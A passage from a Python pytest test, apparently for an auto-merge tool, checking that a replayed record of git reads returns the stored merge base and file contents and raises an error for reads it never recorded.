        clones.show("website", "0" * 40, "package.json")

    replay = am.ReplayGit(json.loads(json.dumps(tape.reads)))
    assert replay.merge_base("website", 5, head) == base
    assert replay.show("website", head, "package.json") == b'{"a": 2}\n'
    assert replay.show("website", head, "uv.lock") is None
    with pytest.raises(am.AutoMergeError, match="the tape has no answer"):
        replay.show("website", head, "other")
